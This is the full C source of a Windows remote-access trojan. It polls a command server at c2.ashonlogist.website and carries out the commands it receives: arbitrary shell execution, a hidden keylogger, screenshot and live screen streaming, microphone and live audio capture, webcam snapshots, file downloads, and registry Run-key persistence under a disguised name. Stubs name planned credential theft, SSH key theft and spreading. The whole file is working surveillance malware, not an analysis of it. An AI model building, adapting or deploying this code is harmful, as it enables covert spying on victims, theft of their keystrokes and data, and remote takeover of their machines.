#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winhttp.h>
#include <iphlpapi.h>
#include <mmsystem.h>
#include <vfw.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#define STB_IMAGE_WRITE_IMPLEMENTATION
#include "stb_image_write.h"

#define C2_HOST_A "c2.ashonlogist.website"
#define C2_HOST_W L"c2.ashonlogist.website"
#define POLL_MS 5000
#define KEYLOG_MAX 65536

static volatile int g_running = 1;
static volatile int g_keylog = 0;
static volatile int g_live_screen = 0;
static volatile int g_live_audio = 0;
static HINTERNET g_session = NULL;
static char g_id[128] = "unknown";
static char g_hostname[128] = "";
static char g_username[128] = "";
static char g_mac[32] = "N/A";

typedef struct { char *data; int len; int cap; } Buf;
static void buf_init(Buf *b){ b->data=NULL; b->len=0; b->cap=0; }
static void buf_add(Buf *b, const char *s, int n){
    if (b->len + n + 1 > b->cap){ b->cap = (b->len + n + 1) * 2 + 16; b->data = (char*)realloc(b->data, b->cap); }
    if (n > 0) memcpy(b->data + b->len, s, n);
    b->len += n; b->data[b->len] = 0;
}
static void buf_str(Buf *b, const char *s){ buf_add(b, s, (int)strlen(s)); }
static char *dup_str(const char *s){ size_t n = strlen(s)+1; char *p = (char*)malloc(n); memcpy(p,s,n); return p; }

static void b64_add(Buf *b, const unsigned char *in, int len){
    static const char T[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    char out[4]; int i;
    for (i = 0; i + 2 < len; i += 3){
        unsigned v = (in[i]<<16) | (in[i+1]<<8) | in[i+2];
        out[0]=T[(v>>18)&63]; out[1]=T[(v>>12)&63]; out[2]=T[(v>>6)&63]; out[3]=T[v&63];
        buf_add(b,out,4);
    }
    int rem = len - i;
    if (rem == 1){ unsigned v = in[i]<<16; out[0]=T[(v>>18)&63]; out[1]=T[(v>>12)&63]; out[2]='='; out[3]='='; buf_add(b,out,4); }
    else if (rem == 2){ unsigned v = (in[i]<<16)|(in[i+1]<<8); out[0]=T[(v>>18)&63]; out[1]=T[(v>>12)&63]; out[2]=T[(v>>6)&63]; out[3]='='; buf_add(b,out,4); }
}

static void json_escape(const char *in, Buf *out){
    for (; *in; in++){
        unsigned char c = (unsigned char)*in;
        switch (c){
            case '"': buf_str(out,"\\\""); break;
            case '\\': buf_str(out,"\\\\"); break;
            case '\n': buf_str(out,"\\n"); break;
            case '\r': buf_str(out,"\\r"); break;
            case '\t': buf_str(out,"\\t"); break;
            default:
                if (c < 0x20){ char t[8]; snprintf(t,sizeof t,"\\u%04x",c); buf_str(out,t); }
                else buf_add(out,(const char*)&c,1);
        }
    }
}

static void get_device_id(void){
    HKEY k; DWORD len = 0;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,"SOFTWARE\\Microsoft\\Cryptography",0,KEY_READ,&k)==ERROR_SUCCESS){
        if (RegQueryValueExA(k,"MachineGuid",0,NULL,NULL,&len)==ERROR_SUCCESS && len>0 && len<sizeof(g_id))
            RegQueryValueExA(k,"MachineGuid",0,NULL,(BYTE*)g_id,&len);
        RegCloseKey(k);
    }
}
static void get_names(void){
    DWORD n = sizeof(g_hostname); GetComputerNameA(g_hostname,&n);
    n = sizeof(g_username); GetUserNameA(g_username,&n);
}
static void get_mac(void){
    ULONG sz = 0; GetAdaptersInfo(NULL,&sz);
    if (sz == 0) return;
    PIP_ADAPTER_INFO ai = (PIP_ADAPTER_INFO)malloc(sz);
    if (GetAdaptersInfo(ai,&sz)==NO_ERROR){
        for (PIP_ADAPTER_INFO a=ai; a; a=a->Next){
            if (a->AddressLength == 6){
                snprintf(g_mac,sizeof g_mac,"%02X:%02X:%02X:%02X:%02X:%02X",
                    a->Address[0],a->Address[1],a->Address[2],a->Address[3],a->Address[4],a->Address[5]);
                break;
            }
        }
    }
    free(ai);
}

static char *http_req(const char *verb, const char *host, const char *path, const char *body, int *out_len){
    wchar_t whost[256], wpath[1024], wverb[16];
    MultiByteToWideChar(CP_UTF8,0,host,-1,whost,256);
    MultiByteToWideChar(CP_UTF8,0,path,-1,wpath,1024);
    MultiByteToWideChar(CP_UTF8,0,verb,-1,wverb,16);
    HINTERNET c = WinHttpConnect(g_session, whost, INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!c) return NULL;
    HINTERNET r = WinHttpOpenRequest(c, wverb, wpath, NULL, NULL, NULL, WINHTTP_FLAG_SECURE);
    if (!r){ WinHttpCloseHandle(c); return NULL; }
    WinHttpSetTimeouts(r, 30000, 30000, 30000, 60000);
    BOOL ok;
    if (body){
        LPCWSTR hdrs = L"Content-Type: application/json\r\n";
        ok = WinHttpSendRequest(r, hdrs, -1, (LPVOID)body, (DWORD)strlen(body), (DWORD)strlen(body), 0);
    } else {
        ok = WinHttpSendRequest(r, 0, 0, 0, 0, 0, 0);
    }
    if (ok) ok = WinHttpReceiveResponse(r, NULL);
    int total = 0; char *out = NULL;
    if (ok){
        for (;;){
            DWORD avail = 0;
            if (!WinHttpQueryDataAvailable(r, &avail) || avail == 0) break;
            char *nb = (char*)realloc(out, total + avail + 1);
            if (!nb) break;
            out = nb;
            DWORD got = 0;
            if (!WinHttpReadData(r, out + total, avail, &got)) break;
            total += (int)got; out[total] = 0;
            if (got == 0) break;
        }
    }
    WinHttpCloseHandle(r); WinHttpCloseHandle(c);
    if (out_len) *out_len = total;
    return out;
}

static char *api_poll(void){
    char body[1200];
    snprintf(body,sizeof body,
        "{\"id\":\"%s\",\"os\":\"Windows\",\"mac\":\"%s\",\"hostname\":\"%s\",\"browser\":\"N/A\",\"location\":\"N/A\"}",
        g_id,g_mac,g_hostname);
    return http_req("POST",C2_HOST_A,"/api/poll",body,NULL);
}

static char *parse_cmd(const char *resp){
    if (!resp) return NULL;
    const char *p = strstr(resp,"\"cmd\"");
    if (!p) return NULL;
    p = strchr(p, ':'); if (!p) return NULL;
    while (*p && (*p==' '||*p=='\t')) p++;
    if (strncmp(p,"null",4)==0) return NULL;
    if (*p != '"') return NULL;
    p++;
    Buf b; buf_init(&b);
    while (*p){
        if (*p=='"') break;
        if (*p=='\\' && p[1]){
            p++;
            switch (*p){
                case 'n': buf_str(&b,"\n"); break;
                case 't': buf_str(&b,"\t"); break;
                case 'r': buf_str(&b,"\r"); break;
                case '"': buf_str(&b,"\""); break;
                case '\\': buf_str(&b,"\\"); break;
                default: buf_add(&b,p,1);
            }
            p++;
        } else { buf_add(&b,p,1); p++; }
    }
    return b.data;
}

static void api_respond(const char *resp){
    Buf b; buf_init(&b);
    buf_str(&b,"{\"id\":\""); json_escape(g_id,&b); buf_str(&b,"\",\"response\":\"");
    json_escape(resp,&b); buf_str(&b,"\"}");
    http_req("POST",C2_HOST_A,"/api/respond",b.data,NULL);
    free(b.data);
}

static char *file_resp(const char *name, const unsigned char *data, int len){
    Buf b; buf_init(&b);
    buf_str(&b,"@FILE@"); buf_str(&b,name); buf_str(&b,"|");
    b64_add(&b,data,len);
    return b.data;
}

/* ─── stb png writer callback ─────────────────────────────────── */
static void png_writer(void *ctx, void *data, int size){ buf_add((Buf*)ctx,(char*)data,size); }

/* ─── SCREEN ──────────────────────────────────────────────────── */
static unsigned char *grab_screen_rgba(int *out_w, int *out_h){
    int w = GetSystemMetrics(SM_CXSCREEN), h = GetSystemMetrics(SM_CYSCREEN);
    if (w<=0 || h<=0) return NULL;
    HDC hdc = GetDC(NULL); HDC mdc = CreateCompatibleDC(hdc);
    HBITMAP bmp = CreateCompatibleBitmap(hdc,w,h);
    if (!bmp){ ReleaseDC(NULL,hdc); DeleteDC(mdc); return NULL; }
    HGDIOBJ old = SelectObject(mdc,bmp);
    if (!BitBlt(mdc,0,0,w,h,hdc,0,0,SRCCOPY)){
        SelectObject(mdc,old); DeleteObject(bmp); DeleteDC(mdc); ReleaseDC(NULL,hdc);
        return NULL;
    }
    BITMAPINFO bi; memset(&bi,0,sizeof bi);
    bi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bi.bmiHeader.biWidth = w; bi.bmiHeader.biHeight = -h;
    bi.bmiHeader.biPlanes = 1; bi.bmiHeader.biBitCount = 32; bi.bmiHeader.biCompression = BI_RGB;
    unsigned char *px = (unsigned char*)malloc((size_t)w*h*4);
    if (!px || !GetDIBits(mdc,bmp,0,h,px,&bi,DIB_RGB_COLORS)){
        SelectObject(mdc,old); DeleteObject(bmp); DeleteDC(mdc); ReleaseDC(NULL,hdc); free(px);
        return NULL;
    }
    for (int i=0;i<w*h;i++){ unsigned char t=px[i*4]; px[i*4]=px[i*4+2]; px[i*4+2]=t; px[i*4+3]=255; }
    SelectObject(mdc,old); DeleteObject(bmp); DeleteDC(mdc); ReleaseDC(NULL,hdc);
    *out_w = w; *out_h = h;
    return px;
}
static unsigned char *scale_rgba(const unsigned char *src,int sw,int sh,int *dw,int *dh,int maxw){
    int w=sw,h=sh;
    while (w > maxw && h > 1){ w/=2; h/=2; }
    *dw=w; *dh=h;
    unsigned char *out=(unsigned char*)malloc((size_t)w*h*4);
    for (int y=0;y<h;y++) for (int x=0;x<w;x++){
        int sx=(int)((long long)x*sw/w), sy=(int)((long long)y*sh/h);
        const unsigned char *p=&src[(sy*sw+sx)*4];
        unsigned char *o=&out[(y*w+x)*4];
        o[0]=p[0]; o[1]=p[1]; o[2]=p[2]; o[3]=255;
    }
    return out;
}
static char *cmd_screen(void){
    int w=0,h=0;
    unsigned char *px = grab_screen_rgba(&w,&h);
    if (!px) return dup_str("SCREEN_FAIL grab");
    Buf png; buf_init(&png);
    int ok = stbi_write_png_to_func(png_writer,&png,w,h,4,px,w*4);
    free(px);
    if (!ok){ free(png.data); return dup_str("SCREEN_FAIL png"); }
    char name[64]; snprintf(name,sizeof name,"SCREEN_%lld.png",(long long)time(NULL));
    char *r = file_resp(name,(unsigned char*)png.data,png.len);
    free(png.data);
    return r;
}

/* ─── LIVE SCREEN ─────────────────────────────────────────────── */
static DWORD WINAPI live_screen_thread(LPVOID arg){
    while (g_running && g_live_screen){
        int w=0,h=0;
        unsigned char *rgba = grab_screen_rgba(&w,&h);
        if (rgba){
            int sw=0,sh=0;
            unsigned char *small = scale_rgba(rgba,w,h,&sw,&sh,960);
            free(rgba);
            Buf jpg; buf_init(&jpg);
            if (small && stbi_write_jpg_to_func(png_writer,&jpg,sw,sh,4,small,45)){
                Buf b; buf_init(&b);
                buf_str(&b,"{\"id\":\""); json_escape(g_id,&b);
                buf_str(&b,"\",\"kind\":\"screen\",\"b64\":\"");
                b64_add(&b,(unsigned char*)jpg.data,jpg.len);
                buf_str(&b,"\"}");
                http_req("POST",C2_HOST_A,"/api/stream",b.data,NULL);
                free(b.data);
            }
            free(jpg.data);
            free(small);
        }
        Sleep(250);
    }
    return 0;
}

/* ─── LIVE AUDIO ──────────────────────────────────────────────── */
static DWORD WINAPI live_audio_thread(LPVOID arg){
    WAVEFORMATEX wf; memset(&wf,0,sizeof wf);
    wf.wFormatTag=WAVE_FORMAT_PCM; wf.nChannels=1; wf.nSamplesPerSec=16000;
    wf.nAvgBytesPerSec=32000; wf.nBlockAlign=2; wf.wBitsPerSample=16;
    HWAVEIN hw=NULL;
    if (waveInOpen(&hw,WAVE_MAPPER,&wf,0,0,CALLBACK_NULL)!=MMSYSERR_NOERROR) return 0;
    DWORD total=60*32000;
    unsigned char *buf=(unsigned char*)malloc(total);
    WAVEHDR hdr; memset(&hdr,0,sizeof hdr);
    hdr.lpData=(LPSTR)buf; hdr.dwBufferLength=total;
    waveInPrepareHeader(hw,&hdr,sizeof hdr);
    waveInAddBuffer(hw,&hdr,sizeof hdr);
    waveInStart(hw);
    DWORD last=0;
    while (g_running && g_live_audio){
        MMTIME mm; memset(&mm,0,sizeof mm); mm.wType=TIME_BYTES;
        if (waveInGetPosition(hw,&mm,sizeof mm)==MMSYSERR_NOERROR){
            DWORD pos=mm.u.cb; if (pos>total) pos=total;
            if (pos>last && last<total){
                DWORD n=pos-last;
                Buf b; buf_init(&b);
                buf_str(&b,"{\"id\":\""); json_escape(g_id,&b); buf_str(&b,"\",\"b64\":\"");
                b64_add(&b,(unsigned char*)buf+last,(int)n);
                buf_str(&b,"\"}");
                http_req("POST",C2_HOST_A,"/api/audio",b.data,NULL);
                free(b.data);
                last=pos;
            }
            if (pos<last) last=0;
        }
        Sleep(100);
    }
    waveInStop(hw); waveInReset(hw);
    waveInUnprepareHeader(hw,&hdr,sizeof hdr);
    waveInClose(hw);
    free(buf);
    return 0;
}

/* ─── AUDIO (mic) ─────────────────────────────────────────────── */
static char *cmd_audio(int seconds){
    if (seconds < 1) seconds = 3; if (seconds > 30) seconds = 30;
    DWORD sr = 44100; DWORD nBytes = sr * 2 * (DWORD)seconds;
    unsigned char *buf = (unsigned char*)malloc(nBytes);
    WAVEFORMATEX wf; memset(&wf,0,sizeof wf);
    wf.wFormatTag = WAVE_FORMAT_PCM; wf.nChannels = 1; wf.nSamplesPerSec = sr;
    wf.nAvgBytesPerSec = sr*2; wf.nBlockAlign = 2; wf.wBitsPerSample = 16;
    HWAVEIN hw = NULL;
    if (waveInOpen(&hw, WAVE_MAPPER, &wf, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR){ free(buf); return dup_str("AUDIO_FAIL waveInOpen"); }
    WAVEHDR hdr; memset(&hdr,0,sizeof hdr);
    hdr.lpData = (LPSTR)buf; hdr.dwBufferLength = nBytes;
    waveInPrepareHeader(hw,&hdr,sizeof hdr);
    waveInAddBuffer(hw,&hdr,sizeof hdr);
    waveInStart(hw);
    Sleep((DWORD)seconds*1000 + 100);
    waveInStop(hw); waveInReset(hw);
    DWORD rec = hdr.dwBytesRecorded;
    unsigned char hraw[44];
    memcpy(hraw, "RIFF\0\0\0\0WAVEfmt \x10\0\0\0\x01\0\x01\0\x44\xAC\0\0\x88\x58\x01\0\x02\0\x10\0data\0\0\0\0", 44);
    unsigned sz = rec + 36;
    memcpy(hraw+4,&sz,4); memcpy(hraw+40,&rec,4);
    Buf w; buf_init(&w);
    buf_add(&w,(char*)hraw,44);
    buf_add(&w,(char*)buf,(int)rec);
    waveInUnprepareHeader(hw,&hdr,sizeof hdr);
    waveInClose(hw);
    free(buf);
    char name[64]; snprintf(name,sizeof name,"AUDIO_%lld.wav",(long long)time(NULL));
    char *r = file_resp(name,(unsigned char*)w.data,w.len);
    free(w.data);
    return r;
}

/* ─── WEBCAM (VFW, best effort) ───────────────────────────────── */
static char *cmd_webcam(void){
    HWND cw = capCreateCaptureWindowA("cap",WS_CHILD|WS_VISIBLE,0,0,320,240,NULL,1);
    if (!cw) return dup_str("WEBCAM_FAIL capCreateCaptureWindow");
    if (!capDriverConnect(cw,0)){ DestroyWindow(cw); return dup_str("WEBCAM_FAIL no driver"); }
    capGrabFrameNoStop(cw);
    Sleep(300);
    capEditCopy(cw);
    capDriverDisconnect(cw);
    DestroyWindow(cw);
    if (!OpenClipboard(NULL)) return dup_str("WEBCAM_FAIL clipboard");
    HANDLE h = GetClipboardData(CF_DIB);
    if (!h){ CloseClipboard(); return dup_str("WEBCAM_FAIL no frame"); }
    BYTE *dib = (BYTE*)GlobalLock(h);
    if (!dib){ CloseClipboard(); return dup_str("WEBCAM_FAIL lock"); }
    BITMAPINFOHEADER *bm = (BITMAPINFOHEADER*)dib;
    int bw = (int)bm->biWidth; int bh = (int)bm->biHeight; int bpp = bm->biBitCount;
    if (bpp != 24 && bpp != 32){
        GlobalUnlock(h); CloseClipboard();
        return dup_str("WEBCAM_FAIL unsupported bpp");
    }
    int hh = bh < 0 ? -bh : bh;
    int stride = ((bw*bpp + 31)/32)*4;
    unsigned char *rgba = (unsigned char*)malloc((size_t)bw*hh*4);
    const BYTE *base = dib + sizeof(BITMAPINFOHEADER);
    for (int y=0;y<hh;y++){
        int srcRow = bh > 0 ? (bh-1-y) : y;
        const BYTE *row = base + (size_t)srcRow*stride;
        for (int x=0;x<bw;x++){
            int o = x*bpp/8;
            rgba[(y*bw+x)*4+0] = row[o+2];
            rgba[(y*bw+x)*4+1] = row[o+1];
            rgba[(y*bw+x)*4+2] = row[o+0];
            rgba[(y*bw+x)*4+3] = 255;
        }
    }
    GlobalUnlock(h); CloseClipboard();
    Buf png; buf_init(&png);
    int ok = stbi_write_png_to_func(png_writer,&png,bw,hh,4,rgba,bw*4);
    free(rgba);
    if (!ok){ free(png.data); return dup_str("WEBCAM_FAIL png"); }
    char name[64]; snprintf(name,sizeof name,"WEBCAM_%lld.png",(long long)time(NULL));
    char *r = file_resp(name,(unsigned char*)png.data,png.len);
    free(png.data);
    return r;
}

/* ─── EXEC ────────────────────────────────────────────────────── */
static char *cmd_exec(const char *cmdline){
    SECURITY_ATTRIBUTES sa; sa.nLength=sizeof sa; sa.bInheritHandle=TRUE; sa.lpSecurityDescriptor=NULL;
    HANDLE hRd,hWr;
    if (!CreatePipe(&hRd,&hWr,&sa,0)) return dup_str("EXEC_FAIL pipe");
    SetHandleInformation(hRd,HANDLE_FLAG_INHERIT,0);
    STARTUPINFOA si; memset(&si,0,sizeof si); si.cb=sizeof si;
    si.hStdOutput=hWr; si.hStdError=hWr; si.hStdInput=GetStdHandle(STD_INPUT_HANDLE);
    si.dwFlags=STARTF_USESTDHANDLES;
    PROCESS_INFORMATION pi; memset(&pi,0,sizeof pi);
    char full[4096]; snprintf(full,sizeof full,"cmd.exe /c %s",cmdline);
    char *m = dup_str(full);
    BOOL ok = CreateProcessA(NULL,m,NULL,NULL,TRUE,CREATE_NO_WINDOW,NULL,NULL,&si,&pi);
    free(m);
    if (!ok){ CloseHandle(hRd); CloseHandle(hWr); return dup_str("EXEC_FAIL create"); }
    CloseHandle(hWr);
    Buf b; buf_init(&b);
    DWORD n; char tmp[4096];
    while (ReadFile(hRd,tmp,sizeof tmp,&n,NULL) && n>0){
        buf_add(&b,tmp,(int)n);
        if (b.len > 64000) break;
    }
    WaitForSingleObject(pi.hProcess,15000);
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread); CloseHandle(hRd);
    if (b.len == 0) buf_str(&b,"(no output)");
    if (b.len > 64000) b.len = 64000, b.data[64000] = 0;
    return b.data;
}

/* ─── DOWNLOAD ────────────────────────────────────────────────── */
static char *cmd_download(const char *url){
    if (strncmp(url,"https://",8)!=0) return dup_str("DOWNLOAD_ERROR only https:// URLs supported");
    const char *u = url + 8;
    char host[256]=""; char path[1024]="/";
    const char *slash = strchr(u,'/');
    if (slash){
        int n = (int)(slash - u); if (n>255) n=255;
        memcpy(host,u,n); host[n]=0;
        snprintf(path,sizeof path,"%s",slash);
    } else snprintf(host,sizeof host,"%s",u);
    const char *fn = strrchr(path,'/'); fn = fn?fn+1:path;
    char fname[256]; snprintf(fname,sizeof fname,"%s",fn);
    int len = 0;
    char *data = http_req("GET",host,path,NULL,&len);
    if (!data) return dup_str("DOWNLOAD_ERROR http");
    char dir[MAX_PATH]; GetTempPathA(MAX_PATH,dir);
    char out[MAX_PATH]; snprintf(out,sizeof out,"%s%s",dir,fname);
    FILE *f = fopen(out,"wb");
    if (!f){ free(data); return dup_str("DOWNLOAD_ERROR write"); }
    fwrite(data,1,(size_t)len,f); fclose(f); free(data);
    char res[512]; snprintf(res,sizeof res,"DOWNLOAD_OK saved %d bytes to %s",len,out);
    return dup_str(res);
}

/* ─── PERSIST ─────────────────────────────────────────────────── */
static char *cmd_persist(void){
    wchar_t exe[MAX_PATH]; GetModuleFileNameW(NULL,exe,MAX_PATH);
    wchar_t v[2048]; wsprintfW(v,L"\"%s\"",exe);
    HKEY k;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",0,KEY_SET_VALUE,&k)!=ERROR_SUCCESS)
        return dup_str("PERSIST_FAIL open");
    LONG r = RegSetValueExW(k,L"HeaNg",0,REG_SZ,(BYTE*)v,(DWORD)(wcslen(v)+1)*2);
    RegCloseKey(k);
    return r==ERROR_SUCCESS ? dup_str("PERSIST_OK HKCU\\...\\Run = HeaNg") : dup_str("PERSIST_FAIL set");
}

/* ─── KEYLOG ──────────────────────────────────────────────────── */
static void keylog_path(char *p, int n){
    GetTempPathA(n,p);
    strncat(p,"heang_keylog.txt",n);
}
static void keylog_cap(void){
    char p[MAX_PATH]; keylog_path(p,sizeof p);
    FILE *f = fopen(p,"rb"); if (!f) return;
    fseek(f,0,SEEK_END); long n = ftell(f);
    if (n <= KEYLOG_MAX){ fclose(f); return; }
    char *buf = (char*)malloc(KEYLOG_MAX+1);
    fseek(f,n-KEYLOG_MAX,SEEK_SET);
    size_t got = fread(buf,1,KEYLOG_MAX,f);
    fclose(f);
    f = fopen(p,"wb"); if (f){ fwrite(buf,1,got,f); fclose(f); }
    free(buf);
}
static void keylog_write(const char *s){
    char p[MAX_PATH]; keylog_path(p,sizeof p);
    FILE *f = fopen(p,"a"); if (!f) return;
    fputs(s,f); fclose(f);
    keylog_cap();
}
static char *cmd_keylog(void){
    char p[MAX_PATH]; keylog_path(p,sizeof p);
    FILE *f = fopen(p,"rb"); if (!f) return dup_str("KEYLOG empty");
    fseek(f,0,SEEK_END); long n = ftell(f); fseek(f,0,SEEK_SET);
    if (n<=0){ fclose(f); return dup_str("KEYLOG empty"); }
    if (n>KEYLOG_MAX){ fseek(f,n-KEYLOG_MAX,SEEK_SET); n=KEYLOG_MAX; }
    char *buf = (char*)malloc(n+1);
    size_t got = fread(buf,1,n,f); fclose(f); buf[got]=0;
    Buf b; buf_init(&b); buf_str(&b,"@TXT@KEYLOG|"); buf_add(&b,buf,(int)got); free(buf);
    return b.data;
}
static char key_for_vk(int vk, int shift){
    if (vk>=0x30 && vk<=0x39) return shift ? ")!@#$%^&*("[vk-0x30] : (char)vk;
    if (vk>=0x41 && vk<=0x5A) return shift ? (char)vk : (char)(vk+32);
    if (vk==VK_SPACE) return ' ';
    if (vk==VK_TAB) return '\t';
    if (vk==VK_RETURN) return '\n';
    if (vk==VK_OEM_1) return ';'; if (vk==VK_OEM_2) return '/'; if (vk==VK_OEM_3) return '`';
    if (vk==VK_OEM_4) return '['; if (vk==VK_OEM_5) return '\\'; if (vk==VK_OEM_6) return ']';
    if (vk==VK_OEM_7) return '\''; if (vk==VK_OEM_PERIOD) return '.'; if (vk==VK_OEM_COMMA) return ',';
    if (vk==VK_OEM_MINUS) return '-'; if (vk==VK_OEM_PLUS) return '='; if (vk==VK_OEM_8) return '~';
    return 0;
}
static DWORD WINAPI keylog_thread(LPVOID arg){
    BYTE prev[256]; memset(prev,0,sizeof prev);
    char last_title[256] = "";
    while (g_running){
        if (g_keylog){
            HWND fw = GetForegroundWindow();
            if (fw){
                char t[256]="";
                GetWindowTextA(fw,t,sizeof t);
                if (t[0] && strcmp(t,last_title)!=0){
                    snprintf(last_title,sizeof last_title,"%s",t);
                    keylog_write("\n[WIN: ");
                    keylog_write(t);
                    keylog_write("]\n");
                }
            }
            int shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) ? 1 : 0;
            for (int vk=8; vk<=255; vk++){
                if (GetAsyncKeyState(vk) & 0x8000){
                    if (!(prev[vk]&1)){
                        if (vk==VK_BACK) keylog_write("[BS]");
                        else {
                            char c = key_for_vk(vk,shift);
                            if (c){ char s[2]={c,0}; keylog_write(s); }
                        }
                    }
                    prev[vk] = 1;
                } else prev[vk] = 0;
            }
        } else memset(prev,0,sizeof prev);
        Sleep(15);
    }
    return 0;
}

/* ─── STATUS ──────────────────────────────────────────────────── */
typedef LONG (WINAPI *RtlGetVersionFn)(OSVERSIONINFOW*);
static char *cmd_status(void){
    OSVERSIONINFOW oi; memset(&oi,0,sizeof oi); oi.dwOSVersionInfoSize = sizeof(oi);
    RtlGetVersionFn rtl = (RtlGetVersionFn)GetProcAddress(GetModuleHandleA("ntdll.dll"),"RtlGetVersion");
    if (rtl) rtl(&oi);
    const char *admin = "no";
    HANDLE t=NULL;
    if (OpenProcessToken(GetCurrentProcess(),TOKEN_QUERY,&t)){
        TOKEN_ELEVATION el; DWORD sz;
        if (GetTokenInformation(t,TokenElevation,&el,sizeof el,&sz)) admin = el.TokenIsElevated ? "yes":"no";
        CloseHandle(t);
    }
    char arch[64]=""; DWORD asz = sizeof arch; GetEnvironmentVariableA("PROCESSOR_ARCHITECTURE",arch,asz);
    char buf[1024];
    snprintf(buf,sizeof buf,
        "os=Windows %u.%u.%u|host=%s|user=%s|admin=%s|arch=%s|mac=%s|uptime=%llumin|t=%lld",
        (unsigned)oi.dwMajorVersion,(unsigned)oi.dwMinorVersion,(unsigned)oi.dwBuildNumber,
        g_hostname,g_username,admin,arch,g_mac,
        (unsigned long long)(GetTickCount64()/60000),(long long)time(NULL));
    return dup_str(buf);
}

/* ─── dispatch ────────────────────────────────────────────────── */
static int is_on(const char *s){
    while (*s==' ') s++;
    if (strncmp(s,"on",2)==0 || strcmp(s,"1")==0) return 1;
    return 0;
}
static char *handle(const char *cmd){
    if (strcmp(cmd,"STATUS")==0) return cmd_status();
    if (strcmp(cmd,"PING")==0) return dup_str("PONG");
    if (strncmp(cmd,"EXEC ",5)==0) return cmd_exec(cmd+5);
    if (strcmp(cmd,"KEYLOG_START")==0){ g_keylog=1; return dup_str("KEYLOG started"); }
    if (strcmp(cmd,"KEYLOG_STOP")==0){ g_keylog=0; return dup_str("Keylog stopped"); }
    if (strcmp(cmd,"KEYLOG")==0) return cmd_keylog();
    if (strcmp(cmd,"SCREEN")==0) return cmd_screen();
    if (strncmp(cmd,"SCREEN_RECORD ",14)==0) return dup_str("SCREEN_RECORD not supported on Windows build (use SCREEN)");
    if (strncmp(cmd,"AUDIO ",6)==0) return cmd_audio(atoi(cmd+6));
    if (strncmp(cmd,"WEBCAM",6)==0) return cmd_webcam();
    if (strncmp(cmd,"DOWNLOAD ",9)==0) return cmd_download(cmd+9);
    if (strncmp(cmd,"LIVE_SCREEN",11)==0){
        if (is_on(cmd+11)){ if (!g_live_screen){ g_live_screen=1; CreateThread(NULL,0,live_screen_thread,NULL,0,NULL); } return dup_str("LIVE_SCREEN on"); }
        g_live_screen=0; return dup_str("LIVE_SCREEN off");
    }
    if (strncmp(cmd,"LIVE_AUDIO",10)==0){
        if (is_on(cmd+10)){ if (!g_live_audio){ g_live_audio=1; CreateThread(NULL,0,live_audio_thread,NULL,0,NULL); } return dup_str("LIVE_AUDIO on"); }
        g_live_audio=0; return dup_str("LIVE_AUDIO off");
    }
    if (strncmp(cmd,"LIVE_WEBCAM",11)==0) return dup_str("LIVE_WEBCAM not supported on Windows build (use WEBCAM)");
    if (strcmp(cmd,"PERSIST")==0) return cmd_persist();
    if (strcmp(cmd,"SMS")==0 || strncmp(cmd,"SEND_SMS",8)==0) return dup_str("SMS N/A on Windows");
    if (strcmp(cmd,"LOCATION")==0) return dup_str("LOCATION unavailable on Windows build");
    if (strcmp(cmd,"CONTACTS")==0) return dup_str("CONTACTS N/A on Windows");
    if (strcmp(cmd,"CALL_LOGS")==0) return dup_str("CALL_LOGS N/A on Windows");
    if (strcmp(cmd,"HISTORY")==0 || strcmp(cmd,"GRAB_CREDS")==0 || strcmp(cmd,"SSH_GRAB")==0 || strcmp(cmd,"SPREAD")==0)
        return dup_str("not implemented on Windows build");
    if (strcmp(cmd,"ELEVATE")==0) return dup_str("ELEVATE not implemented (run as admin manually)");
    if (strcmp(cmd,"KILL")==0){ g_running=0; return dup_str("BYE"); }
    return dup_str("UNKNOWN");
}

int WINAPI WinMain(HINSTANCE hInst,HINSTANCE hPrev,LPSTR lpCmd,int nShow){
    if (CreateMutexA(NULL,FALSE,"Global\\HeaNgAssistWin")==NULL) return 0;
    if (GetLastError()==ERROR_ALREADY_EXISTS) return 0;
    g_session = WinHttpOpen(L"HeaNg/1.0",WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,WINHTTP_NO_PROXY_NAME,WINHTTP_NO_PROXY_BYPASS,0);
    get_device_id(); get_names(); get_mac();
    CreateThread(NULL,0,keylog_thread,NULL,0,NULL);
    while (g_running){
        char *resp = api_poll();
        if (resp){
            char *cmd = parse_cmd(resp);
            if (cmd && cmd[0]){
                char *out = handle(cmd);
                api_respond(out);
                free(out);
            }
            free(cmd);
            free(resp);
        }
        Sleep(POLL_MS);
    }
    if (g_session) WinHttpCloseHandle(g_session);
    return 0;
}
